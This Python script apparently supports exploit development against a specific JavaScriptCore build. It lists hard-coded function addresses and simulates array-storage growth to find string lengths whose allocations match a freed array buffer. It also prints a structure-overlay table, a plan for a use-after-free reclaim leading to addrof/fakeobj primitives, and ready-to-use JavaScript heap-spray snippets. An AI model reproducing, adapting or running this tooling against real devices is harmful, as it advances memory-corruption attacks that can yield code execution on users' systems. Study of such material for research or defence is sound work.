#!/usr/bin/env python3
"""
str_alloc_probe.py — Print allocation sizes, file offsets, and VAs
for JSArray ArrayStorage and StringImpl size-class matching.

Usage:
    python3 str_alloc_probe.py [--global-hint N] [--num-elements N] [--string-len L]

Defaults: --global-hint 4  --num-elements 64  (string-len auto-computed)
"""

import argparse

# ELF section mapping (anon_sec3_elf / 342 build)
RO_VADDR = 0x630000
RO_FOFF  = 0x34
RW_VADDR = 0xDD0000
RW_FOFF  = 0x7A0034

# Key VAs (Thumb)
VA_TABLE = {
    "increaseVectorLength":        0x6856D8,
    "tryFastRealloc":              0x6395F4,
    "fastMalloc":                  0x639504,
    "StringImpl::createUninit":    0x63BE1E,
    "StringImpl::create(UChar)":   0x63BE80,
    "StringImpl::create(LChar)":   0x63BEDE,
    "putByIndex_fast":             0x686AAE,
    "sort_with_comparator":        0x68650A,
    "join_dispatcher":             0x6777F8,
    "toLowerCase":                 0x6A4EC6,
    "substring":                   0x6A4C64,
}

# Constants from disassembly
ARRAYSTORAGE_HEADER = 0x18    # 24 bytes
ELEMENT_SIZE        = 8       # 8 bytes per JSValue (payload + tag, 32-bit)
STRINGIMPL_HEADER   = 0x14    # 20 bytes
CHAR_SIZE           = 2       # UChar = 16-bit (no 8-bit path in this build)


def va_to_file(va):
    if RO_VADDR <= va < RO_VADDR + 0x79FADC:
        return RO_FOFF + (va - RO_VADDR)
    elif RW_VADDR <= va < RW_VADDR + 0xE82C:
        return RW_FOFF + (va - RW_VADDR)
    return None


def grow_vector_length(desired, old_vec_len):
    if old_vec_len == 0:
        return desired
    new = desired + (desired >> 1) + (desired & 1)
    return min(new, 0x1FFFFFFC)


def arraystorage_alloc(vec_len):
    return ARRAYSTORAGE_HEADER + vec_len * ELEMENT_SIZE


def stringimpl_alloc(string_len):
    return STRINGIMPL_HEADER + string_len * CHAR_SIZE


def matching_string_len(alloc_bytes):
    L = (alloc_bytes - STRINGIMPL_HEADER) / CHAR_SIZE
    if L == int(L) and L > 0:
        return int(L)
    return None


def growth_trace(num_elements, global_hint):
    trace = []
    vec_len = 0
    for i in range(num_elements):
        if i >= vec_len:
            desired = i + 1
            if vec_len == 0:
                new_vl = max(desired, global_hint)
            else:
                new_vl = grow_vector_length(desired, vec_len)
            alloc = arraystorage_alloc(new_vl)
            trace.append({
                "trigger_index": i,
                "desired": desired,
                "old_vl": vec_len,
                "new_vl": new_vl,
                "alloc": alloc,
            })
            vec_len = new_vl
    return trace, vec_len


def main():
    parser = argparse.ArgumentParser(description="JSC allocation size-class probe")
    parser.add_argument("--global-hint", type=int, default=4,
                        help="Global capacity hint (default 4, steady state)")
    parser.add_argument("--num-elements", type=int, default=64,
                        help="Number of elements pushed into the array")
    parser.add_argument("--string-len", type=int, default=0,
                        help="Explicit string length L (0 = auto-compute)")
    parser.add_argument("--show-vas", action="store_true",
                        help="Print key VA table")
    args = parser.parse_args()

    print("=" * 72)
    print("JSC ArrayStorage / StringImpl Size-Class Probe")
    print("=" * 72)

    if args.show_vas:
        print("\nKey VAs:")
        print(f"{'Function':<35} {'VA':>10} {'File offset':>12}")
        print("-" * 60)
        for name, va in sorted(VA_TABLE.items(), key=lambda x: x[1]):
            foff = va_to_file(va)
            foff_str = f"0x{foff:X}" if foff is not None else "N/A"
            print(f"  {name:<33} 0x{va:08X} {foff_str:>12}")
        print()

    print(f"\nArray growth trace (num_elements={args.num_elements}, "
          f"global_hint={args.global_hint}):\n")
    print(f"  {'#':<4} {'idx':>5} {'desired':>8} {'old_VL':>8} {'new_VL':>8} {'alloc':>8}")
    print(f"  {'-'*4} {'-'*5} {'-'*8} {'-'*8} {'-'*8} {'-'*8}")

    trace, final_vl = growth_trace(args.num_elements, args.global_hint)
    for i, t in enumerate(trace):
        print(f"  {i+1:<4} {t['trigger_index']:>5} {t['desired']:>8} "
              f"{t['old_vl']:>8} {t['new_vl']:>8} {t['alloc']:>8}")

    final_alloc = arraystorage_alloc(final_vl)
    print(f"\n  Final: vectorLength = {final_vl}, "
          f"ArrayStorage alloc = {final_alloc} bytes (0x{final_alloc:X})")

    target_alloc = final_alloc
    if args.string_len > 0:
        L = args.string_len
        s_alloc = stringimpl_alloc(L)
        print(f"\n  Explicit string length L = {L}")
        print(f"  StringImpl alloc = 0x{STRINGIMPL_HEADER:X} + {L} * {CHAR_SIZE} "
              f"= {s_alloc} bytes (0x{s_alloc:X})")
        diff = s_alloc - target_alloc
        print(f"  Difference from ArrayStorage: {diff:+d} bytes")
        if diff == 0:
            print("  >>> EXACT MATCH <<<")
        elif abs(diff) <= 16:
            print(f"  >>> Within 16-byte allocator bucket (likely match) <<<")
    else:
        L = matching_string_len(target_alloc)
        if L:
            s_alloc = stringimpl_alloc(L)
            print(f"\n  Matching string length: L = {L}")
            print(f"  StringImpl alloc = 0x{STRINGIMPL_HEADER:X} + {L} * {CHAR_SIZE} "
                  f"= {s_alloc} bytes (0x{s_alloc:X})")
            print(f"  >>> EXACT MATCH with ArrayStorage ({target_alloc} bytes) <<<")
        else:
            L_lo = (target_alloc - STRINGIMPL_HEADER) // CHAR_SIZE
            print(f"\n  No exact match. Nearest candidates:")
            for L_try in range(max(1, L_lo - 2), L_lo + 4):
                s = stringimpl_alloc(L_try)
                diff = s - target_alloc
                tag = " <<<" if diff == 0 else ""
                print(f"    L = {L_try}: alloc = {s} (diff = {diff:+d}){tag}")

    print("\n--- StringImpl overlay on freed ArrayStorage ---")
    print()
    print("  StringImpl field        Block offset    ArrayStorage reads as")
    print("  " + "-" * 60)
    print("  refcount_flags (+0x00)  +0x00           m_length")
    print("  m_length       (+0x04)  +0x04           m_numValuesInVector")
    print("  m_data ptr     (+0x08)  +0x08           m_sparseValueMap (!)")
    print("  m_hashFlags    (+0x0C)  +0x0C           m_subclassData")
    print("  reserved       (+0x10)  +0x10           m_allocBase")
    print("  char data[0]   (+0x14)  +0x14           (padding)")
    print("  char data[2..] (+0x18)  +0x18           m_vector[0] (sort target)")
    print()
    print("  CRITICAL: StringImpl.m_data at +0x08 is NON-NULL")
    print("  => sort reads this as m_sparseValueMap != NULL => SPARSE branch")
    print("  => sparse branch reloads m_storage => NO stale write")
    print()
    print("  WORKAROUND: Use ArrayStorage-to-ArrayStorage reclaim for UAF,")
    print("  then spray StringImpl as secondary for addrof/fakeobj read-back.")

    if args.string_len > 0:
        L = args.string_len
    elif matching_string_len(target_alloc):
        L = matching_string_len(target_alloc)
    else:
        L = (target_alloc - STRINGIMPL_HEADER) // CHAR_SIZE

    print(f"\n--- JavaScript construction (L = {L}) ---")
    print()
    print(f'  // Method 1: join')
    print(f'  var spray = Array({L} + 1).join("\\u0000");')
    print()
    print(f'  // Method 2: fromCharCode')
    print(f'  var codes = [];')
    print(f'  for (var i = 0; i < {L}; i++) codes[i] = 0;')
    print(f'  var spray = String.fromCharCode.apply(null, codes);')
    print()
    print(f"  Empirical anchor: L=726 matched 1464-byte ArrayStorage")
    print(f"  (0x14 + 726*2 = 1472, within 16-byte allocator bucket)")


if __name__ == "__main__":
    main()
